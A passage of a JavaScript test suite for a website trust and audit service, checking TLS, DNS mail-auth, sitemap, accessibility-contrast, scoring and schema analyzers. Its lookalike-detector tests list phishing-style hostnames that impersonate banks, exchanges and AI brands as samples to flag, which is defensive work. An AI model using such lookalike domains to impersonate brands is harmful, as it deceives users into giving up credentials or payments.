  `lookalike caps: ${trustLookalike.score}`);
assert.ok(trustLookalike.reasons[0].startsWith("LOOKALIKE"));
const trustTlsBad = combineTrustVerdict(bundle, { ...safetyGood,
  tls: analyzeTlsCert({ host: "example.com", authorized: false,
    authorizationError: "certificate has expired",
    cert: certFixture("Jan  1 00:00:00 2026 GMT"), now: tlsNow }) });
assert.ok(trustTlsBad.score <= 39 && trustTlsBad.payVerdict === "DO_NOT_PAY_YET");
const trustYoung = combineTrustVerdict(bundle,
  { ...safetyGood, domainAge: { ...ageYoung, host: "example.com" } });
assert.ok(trustYoung.score <= 59 && trustYoung.payVerdict !== "PAY_OK",
  `young domain caps: ${trustYoung.score}`);
const trustTlsUnknown = combineTrustVerdict(bundle, { ...safetyGood, tls: tlsDown });
assert.ok(trustTlsUnknown.score <= 74 && trustTlsUnknown.safetyVerdict === "CAUTION");
assert.ok(!JSON.stringify(trustV8Good).includes('"SAFE"'), "never SAFE verdict");
ok("v8 combiner: lookalike/TLS-expired cap 39 DO_NOT_PAY, young-domain cap 59, TLS-unknown cap CAUTION");
// v12 domain-auth: strong/weak/absent pure scoring + combiner deduction
const authStrong = analyzeDomainAuth({ domain: "example.com",
  txt: [["v=spf1 include:_spf.example.net -all"]],
  dmarcTxt: [["v=DMARC1; p=reject; rua=mailto:dmarc@example.com"]],
  mx: [{ exchange: "mail.example.com", priority: 10 }], caa: [{ issue: "letsencrypt.org" }] });
assert.equal(authStrong.score, 100); assert.equal(authStrong.spf.allQualifier, "-");
assert.equal(authStrong.dmarc.policy, "reject"); assert.equal(authStrong.dkim.checked, false);
const authNone = analyzeDomainAuth({ domain: "example.com", txt: [], dmarcTxt: [], mx: [], caa: [] });
assert.equal(authNone.score, 0); assert.ok(authNone.fixes.some((f) => f.includes("DMARC")));
const authWeak = analyzeDomainAuth({ domain: "example.com",
  txt: [["v=spf1 +all"]], dmarcTxt: [["v=DMARC1; p=none"]], mx: [], caa: [] });
assert.ok(authWeak.issues.some((i) => i.includes("+all")) && authWeak.score < 30);
const authMulti = analyzeDomainAuth({ domain: "example.com",
  txt: [["v=spf1 -all"], ["v=spf1 ~all"]], dmarcTxt: [], mx: [{ exchange: ".", priority: 0 }], caa: [] });
assert.equal(authMulti.spf.valid, false); assert.equal(authMulti.mx.nullMx, true);
ok("v12 domain-auth pure: strong=100, absent=0+fixes, +all/p=none weak, multi-SPF invalid, null-MX, DKIM not claimed");
const fakeResolver = {
  resolveTxt: async (n) => n.startsWith("_dmarc.")
    ? [["v=DMARC1; p=quarantine"]] : [["v=spf1 -all"]],
  resolveMx: async () => [{ exchange: "mail.example.com", priority: 10 }],
  resolveCaa: async () => { const e = new Error("no data"); e.code = "ENODATA"; throw e; },
};
const authLive = await checkDomainAuth("www.example.com", { dnsResolver: fakeResolver });
assert.equal(authLive.status, "known"); assert.equal(authLive.domain, "example.com");
assert.equal(authLive.caa.present, false, "ENODATA = positively absent");
const authDown = await checkDomainAuth("www.example.com", { dnsResolver: {
  resolveTxt: async () => { const e = new Error("servfail"); e.code = "ESERVFAIL"; throw e; },
  resolveMx: async () => [], resolveCaa: async () => [] } });
assert.equal(authDown.status, "unknown"); assert.ok(authDown.error.includes("UNKNOWN"));
ok("v12 domain-auth DNS: injected resolver known, ENODATA=absent, SERVFAIL=unknown never absent");
const trustAuthNone = combineTrustVerdict(bundle, { ...safetyGood, domainAuth: authNone });
const trustAuthStrong = combineTrustVerdict(bundle, { ...safetyGood, domainAuth: authStrong });
assert.equal(trustAuthStrong.score - trustAuthNone.score, 5, "no SPF+DMARC deducts exactly 5");
assert.ok(trustAuthNone.reasons.some((r) => r.includes("no SPF and no DMARC")));
assert.ok(trustAuthStrong.reasons.some((r) => r.includes("domain-auth 100/100")));
assert.equal(trustV8Good.domainAuth.status, "unknown", "not-checked default unknown, no deduction");
ok("v12 combiner: domain-auth absent -5, strong reason, unchecked=unknown no deduction");
// v12 sitemap/security.txt depth
const smGood = analyzeSitemap('<?xml version="1.0"?><urlset><url><loc>https://example.com/</loc><lastmod>2026-12-20</lastmod></url><url><loc>https://example.com/a</loc><lastmod>2026-12-01</lastmod></url></urlset>',
  200, "https://example.com/", Date.parse("2026-12-31T00:00:00Z"));
assert.equal(smGood.kind, "urlset"); assert.equal(smGood.urlCount, 2);
assert.equal(smGood.lastmodAgeDays, 11); assert.equal(smGood.sameHostRatio, 1);
assert.equal(smGood.issues.length, 0);
const smStale = analyzeSitemap("<sitemapindex><sitemap><loc>https://other.example/s.xml</loc><lastmod>2024-01-01</lastmod></sitemap></sitemapindex>",
  200, "https://example.com/", Date.parse("2026-12-31T00:00:00Z"));
assert.equal(smStale.kind, "sitemapindex");
assert.ok(smStale.issues.some((i) => i.includes("stale")) && smStale.issues.some((i) => i.includes("only 0/1")));
assert.equal(analyzeSitemap("not found", 404, "https://example.com/").present, false);
ok("v12 sitemap depth: urlset/index kind, urlCount, lastmod age, same-host ratio, stale+off-host issues");
const secGood = analyzeSecurityTxt("Contact: mailto:security@example.com\nExpires: 2027-06-01T00:00:00.000Z\nCanonical: https://example.com/.well-known/security.txt\nPolicy: https://example.com/policy\n",
  200, "https://example.com/", Date.parse("2026-12-31T00:00:00Z"));
assert.equal(secGood.present, true); assert.equal(secGood.expired, false);
assert.equal(secGood.issues.length, 0);
const secExpired = analyzeSecurityTxt("Contact: mailto:security@example.com\nExpires: 2025-01-01T00:00:00.000Z\n",
  200, "https://example.com/", Date.parse("2026-12-31T00:00:00Z"));
assert.equal(secExpired.expired, true);
assert.ok(secExpired.fixes.some((f) => f.includes("Renew")) && secExpired.issues.some((i) => i.includes("Canonical")));
assert.equal(analyzeSecurityTxt("<html>hi</html>", 200, "https://example.com/").present, false);
ok("v12 security.txt depth: RFC9116 contact/expires/canonical/policy, expired flagged + renew fix");
// v13 canonical+hreflang consistency: clean set, broken set, absent hreflang is not an issue
const chGood = analyzeCanonicalHreflang(
  `<link rel="canonical" href="https://example.com/page"><link rel="alternate" hreflang="en" href="https://example.com/page"><link rel="alternate" hreflang="hi-IN" href="https://example.com/hi/page"><link rel="alternate" hreflang="x-default" href="https://example.com/page">`,
  "https://example.com/page");
assert.equal(chGood.canonical.selfReferencing, true); assert.equal(chGood.hreflang.xDefault, true);
assert.equal(chGood.hreflang.selfReferencing, true); assert.equal(chGood.issues.length, 0, chGood.issues.join(";"));
assert.ok(chGood.notChecked.some((x) => x.includes("reciprocal")), "return tags honestly notChecked");
const chBad = analyzeCanonicalHreflang(
  `<link rel="canonical" href="/page?utm=1"><link rel="canonical" href="http://other.example/page"><link rel="alternate" hreflang="en_US" href="/en/page"><link rel="alternate" hreflang="en" href="https://example.com/en/page"><link rel="alternate" hreflang="en" href="https://example.com/en2/page">`,
  "https://example.com/page");
assert.equal(chBad.canonical.count, 2); assert.equal(chBad.canonical.absolute, false);
assert.ok(chBad.issues.some((i) => i.includes("2 canonical")) && chBad.issues.some((i) => i.includes("relative")));
assert.deepEqual(chBad.hreflang.invalid, ["en_US"]); assert.deepEqual(chBad.hreflang.duplicates, ["en"]);
assert.ok(chBad.issues.some((i) => i.includes("x-default")) && chBad.issues.some((i) => i.includes("self-referencing")));
assert.ok(chBad.fixes.length >= 4);
const chNone = analyzeCanonicalHreflang(`<link rel="canonical" href="https://example.com/">`, "https://example.com/");
assert.equal(chNone.hreflang.present, false); assert.equal(chNone.issues.length, 0, "no hreflang = fine for single-language");
const chCross = analyzeCanonicalHreflang(`<link rel="canonical" href="https://other.example/page">`, "https://example.com/page");
assert.equal(chCross.canonical.crossHost, true);
assert.ok(chCross.issues.some((i) => i.includes("different host") && i.includes("verify")));
assert.equal(good.canonicalHreflang.canonical.selfReferencing, true, "analyzeHtml carries canonicalHreflang, score unchanged");
ok("v13 canonical+hreflang: self/x-default clean, multi+relative+invalid+duplicate flagged, absent hreflang ok, cross-host verify");
// v14 JSON-LD validity: {} / broken JSON no longer pass; graph types, absent honest
const sdGood = analyzeStructuredData(`<script type="application/ld+json">{"@context":"https://schema.org","@graph":[{"@type":"WebSite","name":"Example","url":"https://example.com/"},{"@type":["Organization","LocalBusiness"],"name":"Example"}]}</script>`);
assert.equal(sdGood.validBlocks, 1); assert.equal(sdGood.hasGraph, true);
assert.deepEqual(sdGood.types, ["WebSite", "Organization", "LocalBusiness"]);
assert.equal(sdGood.schemaOrgContext, true); assert.equal(sdGood.issues.length, 0, sdGood.issues.join(";"));
assert.ok(sdGood.notChecked.some((x) => x.includes("rich-result")), "rich results honestly notChecked");
const sdEmpty = analyzeStructuredData(`<script type="application/ld+json">{}</script>`);
assert.equal(sdEmpty.validBlocks, 1); assert.equal(sdEmpty.types.length, 0);
assert.ok(sdEmpty.issues.some((i) => i.includes("no @type")), "{} flagged, not a pass");
const sdBroken = analyzeStructuredData(`<script type='application/ld+json'>{"@type":"WebSite",}</script><script type="application/ld+json"></script>`);
assert.equal(sdBroken.invalidBlocks, 1); assert.equal(sdBroken.emptyBlocks, 1);
assert.ok(sdBroken.issues.some((i) => i.includes("invalid JSON")) && sdBroken.fixes.length >= 2);
const sdNone = analyzeStructuredData(`<html><body>hi</body></html>`);
assert.equal(sdNone.present, false);
assert.ok(sdNone.issues[0].includes("no JSON-LD block in static HTML"), "absent worded precisely, never no-structured-data claim");
const sdVocab = analyzeStructuredData(`<script type="application/ld+json">{"@context":"https://example.org/vocab","@type":"Thing"}</script>`);
assert.ok(sdVocab.issues.some((i) => i.includes("not schema.org") && i.includes("verify")));
const metaEmptyLd = analyzeMeta(`<html lang="en"><head><title>A Very Good Website Title Here</title><script type="application/ld+json">{}</script></head><body><h1>Hi</h1></body></html>`, "https://example.com/", 200);
assert.equal(metaEmptyLd.checks.find((c) => c.id === "json_ld").pass, false, "meta {} JSON-LD fails json_ld (false pass closed)");
assert.equal(good.structuredData.types[0], "WebSite", "analyzeHtml carries structuredData, score unchanged");
ok("v14 JSON-LD: graph types+schema.org clean, {}/broken/empty flagged never pass, absent precise, non-schema verify");
// v16 indexability: noindex/none/nofollow, bot-specific, X-Robots-Tag, conflicts
const ixNone = analyzeIndexability(`<html><head><title>x</title></head></html>`);
assert.equal(ixNone.verdict, "indexable_by_meta"); assert.equal(ixNone.present, false); assert.equal(ixNone.issues.length, 0);
const ixNo = analyzeIndexability(`<meta content="noindex, nofollow" name="robots">`);
assert.equal(ixNo.verdict, "noindex"); assert.equal(ixNo.indexableByMeta, false); assert.equal(ixNo.nofollow, true);
assert.ok(ixNo.issues[0].includes("verify intentional") && ixNo.fixes.length >= 1);
assert.ok(ixNo.notChecked.some((x) => x.includes("robots.txt crawl")), "robots.txt honestly notChecked here");
const ixBot = analyzeIndexability(`<meta name="googlebot" content="none">`);
assert.equal(ixBot.verdict, "bot_specific_noindex"); assert.equal(ixBot.indexableByMeta, true);
const ixHdr = analyzeIndexability(`<html></html>`, { "x-robots-tag": "noindex" });
assert.equal(ixHdr.verdict, "noindex", "X-Robots-Tag noindex caught");
const ixHdrBot = analyzeIndexability(`<html></html>`, { "x-robots-tag": "googlebot: noindex, nofollow" });
assert.equal(ixHdrBot.verdict, "bot_specific_noindex", "bot-prefixed X-Robots-Tag parsed");
assert.equal(ixHdrBot.botSpecific[0].bot, "googlebot");
const ixConflict = analyzeIndexability(`<meta name="robots" content="index, noindex"><meta name="robots" content="follow">`);
assert.ok(ixConflict.issues.some((i) => i.includes("conflicting")) && ixConflict.issues.some((i) => i.includes('2 meta name="robots"')));
const metaNoindex = analyzeMeta(`<html lang="en"><head><title>A Very Good Website Title Here</title><meta name="robots" content="noindex"></head><body><h1>Hi</h1></body></html>`, "https://example.com/", 200);
assert.equal(metaNoindex.indexability.verdict, "noindex", "meta carries indexability");
assert.equal(good.indexability.verdict, "indexable_by_meta", "analyzeHtml carries indexability, score unchanged");
assert.ok(good.markdown.includes("Indexability: indexable_by_meta"), "audit markdown indexability line");
ok("v16 indexability: absent ok, noindex/none/bot/X-Robots-Tag/conflict/duplicate flagged verify-intentional, score unchanged");

// WCAG static: good/bad fixtures, placeholder is not a label, empty alt ok
assert.equal(good.accessibility.passed, "6/6"); assert.equal(good.accessibility.score, 100);
assert.ok(good.accessibility.notChecked.some((x) => x.includes("1.4.3 Contrast")), "contrast notChecked");
assert.ok(good.markdown.includes("WCAG static subset") && good.markdown.includes("Not checked"));
const a11yBad = analyzeAccessibility(`<html lang="!!"><body><h1></h1><h3>Skip</h3><img src="x.png"><a href="/x">click here</a><a href="/y"></a><input placeholder="Email"><select aria-label="Country"></select><textarea></textarea><button></button></body></html>`);
assert.equal(a11yBad.passed, "0/6", JSON.stringify(a11yBad.checks));
assert.ok(a11yBad.checks.find((c) => c.id === "form_labels").detail.includes("placeholder-only"));
assert.ok(a11yBad.checks.find((c) => c.id === "heading_order").detail.includes("h1>h3"));
const a11yOk = analyzeAccessibility(`<html lang="en-IN"><body><h1>T</h1><h2>S</h2><img src="x.png" alt=""><label for="e">Email</label><input id="e"><input type="hidden"><input type="submit" value="Go"><a href="/x"><img src="i.png" alt="Home"></a><button aria-label="Menu"></button></body></html>`);
assert.equal(a11yOk.passed, "6/6", JSON.stringify(a11yOk.checks));
// redirect chain integration: mocked fetch, validator identity (SSRF guard itself tested above)
{
  const realFetch = globalThis.fetch; let call = 0;
  globalThis.fetch = async () => {
    call++;
    if (call === 1) return new Response(null, { status: 301, headers: { location: "https://a.example/" } });
    if (call === 2) return new Response(null, { status: 302, headers: { location: "https://b.example/final" } });
    return new Response("<html>ok</html>", { status: 200, headers: { "content-type": "text/html" } });
  };
  try {
    const f = await _fetchCappedForTests(new URL("http://a.example/"), async (href) => new URL(href));
    assert.equal(f.redirectHops, 2); assert.equal(f.finalUrl, "https://b.example/final");
    assert.deepEqual(f.redirectChain.map((h) => h.status), [301, 302]);
  } finally { globalThis.fetch = realFetch; }
}
ok("v7 redirect chain: 301->302->200 hops=2 chain+finalUrl recorded");
ok("v7 WCAG static: 6 checks, placeholder!=label, empty-alt decorative ok, heading skip/empty, vague links, contrast notChecked");
// v9: expanded lookalike corpus (196 brands) + false-positive guards
assert.equal(LOOKALIKE_BRAND_COUNT, LOOKALIKE_BRANDS.length);
assert.ok(LOOKALIKE_BRAND_COUNT >= 190, `brand corpus expanded: ${LOOKALIKE_BRAND_COUNT}`);
assert.equal(new Set(LOOKALIKE_BRANDS.map(([b]) => b)).size, LOOKALIKE_BRAND_COUNT, "no duplicate brands");
for (const [brand, officials] of LOOKALIKE_BRANDS) {
  for (const d of officials) {
    const r = analyzeLookalike(`www.${d}`);
    assert.ok(r.official && r.status === "no_lookalike_found",
      `official ${brand} domain ${d} not flagged: ${r.status}`);
  }
  assert.equal(analyzeLookalike(`${brand}.xyz`).status, "lookalike",
    `exact brand ${brand} on wrong TLD flagged`);
}
for (const h of ["kraken-secure-login.xyz", "hdfcbank-kyc-verify.example",
    "coinbase-airdrop-claim.xyz", "stripe-checkout.example.com",
    "login.chatgpt.evil.example", "midjourney.xyz", "phonepe-refund.example"])
  assert.equal(analyzeLookalike(h).status, "lookalike", h);
for (const h of ["canvas.com", "sigma.com", "switch.com", "tomato.com",
    "pineapple.com", "grow.com", "stream.com", "acknowledger.com",
    "www.uidai.gov.in", "www.kraken.com", "groww.in"])
  assert.equal(analyzeLookalike(h).status, "no_lookalike_found", `FP guard ${h}`);
assert.equal(analyzeLookalike("example.com").brandCorpusSize, LOOKALIKE_BRAND_COUNT);
assert.ok(analyzeLookalike("example.com").meaning.includes(`${LOOKALIKE_BRAND_COUNT}-brand`));
ok(`v9 lookalike corpus: ${LOOKALIKE_BRAND_COUNT} brands, every official domain clean, every exact-brand wrong-TLD flagged, common-word FP guards`);
// v9: static contrast estimate (declared colours only, NOT rendered)
assert.equal(contrastRatio("#000000", "#ffffff"), 21);
assert.equal(contrastRatio("#777777", "#ffffff"), 4.48);
assert.equal(contrastRatio("hsl(0, 0%, 0%)", "white"), 21);
assert.equal(contrastRatio("rgba(0,0,0,0.5)", "#ffffff"), 3.95, "v17: alpha fg composited over known opaque bg");
assert.equal(contrastRatio("#ffffff", "rgba(0,0,0,0.5)"), null, "alpha bg, backdrop unknown = unknown, not guessed");
assert.equal(parseCssColor("var(--ink)", { "--ink": "#123456" }).css, "rgb(18,52,86)");
const cs = analyzeStaticContrast(`<style>:root{--ink:#777777}body{color:#111111;background:#ffffff}.muted{color:var(--ink);background-color:#ffffff}.hero{color:#ffffff;background:linear-gradient(#000,#333)}p{color:rgba(0,0,0,0.5);background:#ffffff}.note{color:#767676}</style><p style="color:#000;background:#fff">x</p>`);
assert.equal(cs.status, "static_pairs_estimated");
assert.equal(cs.renderedContrastChecked, false);
assert.equal(cs.pairsChecked, 5, JSON.stringify(cs.pairs)); // body, .muted, p alpha-composited, .note vs page bg, inline
assert.equal(cs.compositedPairs, 1, "v17 alpha pair composited, labelled");
assert.equal(cs.failingAaNormal, 2); assert.equal(cs.worstRatio, 3.95);
assert.ok(cs.pairs.some((x) => x.source === ".note" && x.basis.includes("assumed")), "page-background assumption labelled");
assert.equal(cs.skipped.unresolvable, 1, "gradient background unresolvable");
assert.equal(cs.skipped.alphaSkipped, 0, "v17 alpha over known bg composited, not skipped");
const csNone = analyzeStaticContrast(`<html lang="en"><body><h1>No styles</h1></body></html>`);
assert.equal(csNone.status, "no_static_pairs_found");
assert.equal(csNone.pairsChecked, 0); assert.equal(csNone.worstRatio, null);
assert.ok(csNone.note.includes("UNKNOWN") && csNone.note.includes("not a pass"), "no pairs != pass");
const a11yCs = analyzeAccessibility(`<html lang="en"><head><style>body{color:#777;background:#fff}</style></head><body><h1>T</h1><img src="x.png" alt=""></body></html>`);
assert.equal(a11yCs.contrastStatic.failingAaNormal, 1);
assert.ok(a11yCs.notChecked.some((x) => x.includes("1.4.3 Contrast") && x.includes("NOT checked")),
  "rendered contrast still notChecked");
assert.ok(good.markdown.includes("Static contrast estimate") && good.markdown.includes("NOT rendered"));
ok("v9 static contrast: WCAG ratio on declared pairs only, var()/page-bg assumption labelled, gradient skipped, alpha composited over known backdrop (v17), no-pairs=unknown, rendered still notChecked");
// v17: modern colours + alpha compositing depth (rendered-contrast gap, static side)
assert.equal(contrastRatio("oklch(0 0 0)", "oklch(1 0 0)"), 21, "oklch black/white");
assert.equal(contrastRatio("oklch(100% 0 0)", "#000000"), 21, "oklch % lightness");
assert.equal(parseCssColor("oklch(0.628 0.2577 29.23)").css, "rgb(255,0,0)", "oklch sRGB red round-trip");
assert.equal(contrastRatio("lab(100% 0 0)", "lab(0% 0 0)"), 21, "lab white/black");
assert.equal(contrastRatio("lch(100% 0 0)", "#000000"), 21, "lch white/black");
assert.equal(parseCssColor("oklch(0.5 0.1 250 / 50%)").a, 0.5, "oklch alpha slash");
assert.equal(parseCssColor("oklch(banana)"), null, "invalid oklch unresolvable");
const csModern = analyzeStaticContrast(`<style>body{color:#111;background:#fff}.tw{color:oklch(0.55 0.02 260);background:oklch(1 0 0)}.veil{color:#fff;background:rgba(0,0,0,0.6)}.orphan{color:rgba(0,0,0,0.5);background:rgba(255,255,255,0.5)}</style>`);
assert.ok(csModern.pairs.some((x) => x.source === ".tw" && x.ratio > 3), "Tailwind-style oklch pair estimated, not unknown");
const veil = csModern.pairs.find((x) => x.source === ".veil");
assert.ok(veil?.composited && veil.background === "rgb(102,102,102)" && veil.basis.includes("composited over declared page"), "translucent bg composited over page bg, labelled");
const orphan = csModern.pairs.find((x) => x.source === ".orphan");
assert.ok(orphan?.composited && orphan.ratio === 3.95, "alpha fg over alpha bg over declared page bg: full known chain composited");
const csNoPage = analyzeStaticContrast(`<style>.x{color:#fff;background:rgba(0,0,0,0.6)}</style>`);
assert.equal(csNoPage.pairsChecked, 0); assert.equal(csNoPage.skipped.alphaSkipped, 1, "alpha bg, no declared page bg = skipped unknown");
assert.equal(csNoPage.status, "no_static_pairs_found");
ok("v17 contrast depth: oklch/lab/lch converted (CSS Color 4), alpha composited only over known opaque declared backdrop + labelled, unknown backdrop skipped, rendered still notChecked");
// v9: TLS presented chain + cipher/ALPN (injected, no network)
const chainLeaf = certFixture("Jan  1 00:00:00 2028 GMT", { fingerprint256: "AA:AA" });
const chainInter = { valid_from: "Jan  1 00:00:00 2025 GMT", valid_to: "Jan  1 00:00:00 2030 GMT",
  issuer: { O: "Root CA", CN: "Root CA" }, subject: { O: "Fixture CA", CN: "Fixture CA" },
  fingerprint256: "BB:BB" };
const chainRoot = { valid_from: "Jan  1 00:00:00 2020 GMT", valid_to: "Jan  1 00:00:00 2040 GMT",
  issuer: { O: "Root CA", CN: "Root CA" }, subject: { O: "Root CA", CN: "Root CA" },
  fingerprint256: "CC:CC" };
chainLeaf.issuerCertificate = chainInter;
chainInter.issuerCertificate = chainRoot;
chainRoot.issuerCertificate = chainRoot; // self-signed root loop
assert.equal(extractTlsChain(chainLeaf).length, 3, "chain extraction loop-guarded");
const tlsChain = analyzeTlsCert({ host: "example.com", authorized: true, cert: chainLeaf,
  chain: extractTlsChain(chainLeaf), cipher: { name: "TLS_AES_256_GCM_SHA384", version: "TLSv1.3" },
  alpnProtocol: "h2", protocol: "TLSv1.3", now: tlsNow });
assert.equal(tlsChain.chainLength, 3); assert.equal(tlsChain.chainPresentedByServer, true);
assert.equal(tlsChain.chainEndsSelfSigned, true);
assert.equal(tlsChain.chain[0].depth, 0); assert.equal(tlsChain.chain[2].subject, "Root CA");
assert.equal(tlsChain.cipher.name, "TLS_AES_256_GCM_SHA384"); assert.equal(tlsChain.alpnProtocol, "h2");
assert.ok(tlsChain.chainNote.includes("revocation") && tlsChain.chainNote.includes("NOT checked"),
  "chain note honest about revocation/CT");
assert.equal(tlsValid.chainLength, 1, "leaf-only fixture chain length 1");
assert.equal(tlsValid.chainPresentedByServer, false);
const tlsProbeChain = await checkTlsCertificate("https://example.com/", { now: tlsNow,
  tlsConnectImpl: async () => ({ authorized: true, authorizationError: null,
    cert: chainLeaf, chain: extractTlsChain(chainLeaf),
    cipher: { name: "TLS_AES_128_GCM_SHA256", version: "TLSv1.3" },
    alpnProtocol: "http/1.1", protocol: "TLSv1.3" }) });
assert.equal(tlsProbeChain.chainLength, 3); assert.equal(tlsProbeChain.status, "valid");
ok("v9 TLS chain: presented chain leaf->root loop-guarded, cipher/ALPN, revocation/CT explicitly not checked");

// v10: deterministic scoring evidence on every analyzer/combiner.
{
  const ev = scoringEvidence([{ id: "a", pass: true }, { id: "b", pass: false }, { id: "c", pass: true }]);
  assert.equal(ev.score, 67); assert.equal(ev.passedChecks, 2); assert.equal(ev.totalChecks, 3);
  assert.deepEqual(ev.failedChecks, ["b"]); assert.equal(ev.deterministic, true);
  assert.equal(gradeFor(90), "A"); assert.equal(gradeFor(89), "B"); assert.equal(gradeFor(39), "F");
  // recomputable: scoring.score always equals the headline score
  for (const r of [good, meta, llms, robots, hdrs, xp])
    assert.equal(r.scoring.score, r.score, `scoring recomputes ${r.check || "audit"}`);
  assert.equal(good.accessibility.scoring.score, good.accessibility.score, "a11y scoring");
  assert.deepEqual(good.scoring.failedChecks, good.fixes, "audit failedChecks = fixes");
  assert.equal(bundle.scoring.score, bundle.score, "agent-ready scoring");
  assert.equal(bundle.scoring.components.meta, meta.score, "agent-ready components");
  assert.equal(trust.scoring.score, trust.score, "trust scoring");
  assert.ok(trust.scoring.components.baseScore >= trust.score, "trust base >= capped final");
  assert.equal(pp.scoring.score, pp.score, "prepay scoring");
  assert.equal(pp.scoring.components.x402TermsScore, xp.score, "prepay terms component");
  assert.equal(pkgGood.scoring.score, pkgGood.score, "package scoring");
  assert.equal(pkgGhost.scoring.score, 0, "package not-found scoring forces 0");
  // determinism: same input twice -> identical scoring object
  assert.deepEqual(analyzeHeaders({}, "https://example.com/", 200).scoring,
    analyzeHeaders({}, "https://example.com/", 200).scoring, "scoring deterministic");
  ok("v10 scoring evidence: formula+components+failedChecks recompute every headline score, deterministic");
}




// Lane-B merge: output/input schemas vs real analyzer shapes.
// Minimal JSON-Schema validator (subset our schemas use) — no new dep;
// ajv is only a transitive dep and must not be required by tests.
function schemaErrors(schema, value, path = "$") {
  const errs = [];
  if (schema.anyOf) {
    if (!schema.anyOf.some((sub) => schemaErrors(sub, value, path).length === 0))
      errs.push(`${path}: matches no anyOf branch`);
    return errs;
  }
  if ("const" in schema && value !== schema.const) errs.push(`${path}: !== const ${JSON.stringify(schema.const)}`);
  if (schema.enum && !schema.enum.includes(value)) errs.push(`${path}: ${JSON.stringify(value)} not in enum`);
  const types = schema.type ? [].concat(schema.type) : null;
  const typeOf = (v) => v === null ? "null" : Array.isArray(v) ? "array"
    : Number.isInteger(v) ? "integer" : typeof v;
  if (types && !types.some((t) => t === typeOf(value) || (t === "number" && typeOf(value) === "integer"))) {
    errs.push(`${path}: type ${typeOf(value)} not in ${types}`);
    return errs;
  }
  if (typeof value === "string") {
    if (schema.pattern && !new RegExp(schema.pattern).test(value)) errs.push(`${path}: pattern ${schema.pattern}`);
    if (schema.minLength != null && value.length < schema.minLength) errs.push(`${path}: too short`);
    if (schema.maxLength != null && value.length > schema.maxLength) errs.push(`${path}: too long`);
  }
  if (typeof value === "number") {
    if (schema.minimum != null && value < schema.minimum) errs.push(`${path}: < minimum`);
    if (schema.maximum != null && value > schema.maximum) errs.push(`${path}: > maximum`);
  }
  if (Array.isArray(value) && schema.items)
    value.forEach((v, i) => errs.push(...schemaErrors(schema.items, v, `${path}[${i}]`)));
  if (value && typeof value === "object" && !Array.isArray(value)) {
    for (const k of schema.required || [])
      if (!(k in value)) errs.push(`${path}: missing required ${k}`);
    for (const [k, v] of Object.entries(value)) {
      if (schema.properties?.[k]) errs.push(...schemaErrors(schema.properties[k], v, `${path}.${k}`));
      else if (schema.additionalProperties === false) errs.push(`${path}: additional property ${k}`);
      else if (schema.additionalProperties && typeof schema.additionalProperties === "object")
        errs.push(...schemaErrors(schema.additionalProperties, v, `${path}.${k}`));
    }
  }
  return errs;
}
const assertSchema = (schema, value, label) => {
  const errs = schemaErrors(schema, value);
  assert.deepEqual(errs, [], `${label}: ${errs.join("; ")}`);
};
assertSchema(CheckResult, meta, "meta vs CheckResult");
assertSchema(CheckResult, llms, "llms vs CheckResult");
assertSchema(CheckResult, robots, "robots vs CheckResult");
assertSchema(CheckResult, analyzeRobots("", 0, "https://example.com/robots.txt"), "robots absent (aiCrawlers=no robots.txt)");
assertSchema(CheckResult, hdrs, "headers vs CheckResult");
assertSchema(X402Result, xp, "x402 vs X402Result");
assertSchema(AgentReadyResult, bundle, "agent-ready vs AgentReadyResult");
assertSchema(TrustResult, trust, "trust unknown vs TrustResult");
assertSchema(TrustResult, blocked, "trust listed (parts null) vs TrustResult");
assertSchema(TrustResult, trustListed, "trust listed combiner vs TrustResult");
assertSchema(TrustResult, trustV8Good, "trust v8 good vs TrustResult");
assertSchema(TrustResult, blockedSecond, "trust v8 secondary-blocked vs TrustResult");
assertSchema(TrustResult, trustLookalike, "trust v8 lookalike vs TrustResult");
assertSchema(AuditResult, { ...good, grade: "A", pageScore: good.score, agentFileScore: 57,
  headers: hdrs, agentFiles: { llmsTxt: { present: true, status: 200, bytes: 420 } },
  truncated: false, note: "static only" }, "audit composite vs AuditResult");
assertSchema(PrepayResult, { check: "prepay", url: xp.url, priceUsd: 0.002, ...pp,
  terms: xp.terms, payToWallet: { address: PAY_TO, chain: "Base (eip155:8453)", eth: 0.01,
    usdc: 12.5, txCount: 500, isContract: false },
  x402Checks: xp.checks, warnings: xp.warnings, note: "unpaid probe" }, "prepay vs PrepayResult");
assertSchema(PrepayResult, { check: "prepay", url: "https://example.com/", priceUsd: null, ...pp2,
  terms: null, payToWallet: null, x402Checks: [], warnings: [], note: "unpaid probe" },
  "prepay non-402 (null terms/wallet) vs PrepayResult");
assertSchema(PackageResult, { check: "package-safety", ecosystem: "npm", name: "express",
  version: "5.3.0", latestVersion: "5.3.0", exists: true, ...pkgGood, typosquat: null, vulns: [],
  facts: { deprecated: null, yanked: false,
    installScripts: [{ name: "postinstall", command: "node x.js" }], sdistOnly: false,
    publishedAt: "2020-01-01T00:00:00Z", createdAt: "2010-01-01T00:00:00Z",
    weeklyDownloads: 1000000, maintainers: 5, license: "MIT",
    repository: "https://github.com/expressjs/express", osvOk: true },
  sources: ["https://registry.npmjs.org/express"], note: "metadata only" }, "package vs PackageResult");
assertSchema(GenerateResult, { generate: "llms.txt", url: "https://example.com/", title: "Example",
  pagesUsed: 2, sitemapUrls: 0, sitemapPresent: false, robotsPresent: true, existingScore: null,
  existingPresent: false, install: "Save llmsTxt as /llms.txt", llmsTxt: gen, generatedScore: 100 },
  "generate (existingScore null) vs GenerateResult");
const fixtureReceipt = { report_id: "11111111-1111-4111-8111-111111111111",
  route: "POST /check/meta", method: "POST", price: "$0.002", priceUsdc: "0.002",
  amountAtomic: "2000", currency: "USDC", network: "Base mainnet", networkId: "eip155:8453",
  payTo: PAY_TO, serviceVersion: "0.20.0", issuedAt: "2026-12-31T00:00:00.000Z",
  requestId: "fixture", input: { url: "https://example.com" }, sample: true,
  note: "Report reference; settlement proof is the x402 payment-response header." };
assertSchema(Receipt, fixtureReceipt, "Receipt fixture");
assertSchema(wrap("result", CheckResult),
  { ok: true, report_id: fixtureReceipt.report_id, receipt: fixtureReceipt, result: meta },
  "wrap envelope v11 report_id+receipt");
assert.ok(schemaErrors(wrap("result", CheckResult), { ok: true, result: meta }).length > 0,
  "v11 wrap rejects envelope without report_id/receipt");
assertSchema(ErrorBody, { ok: false, code: "invalid_input", error: "url is required",
  retryable: false, requestId: "abc", hint: 'body must be {"url":"https://..."}' }, "ErrorBody");
assert.ok(schemaErrors(ErrorBody, { ok: false, error: "old shape" }).length > 0, "old error shape rejected by ErrorBody");
ok("schemas: all 14-route result shapes validate vs real analyzer fixtures (incl parts-null, null terms, installScripts objects)");
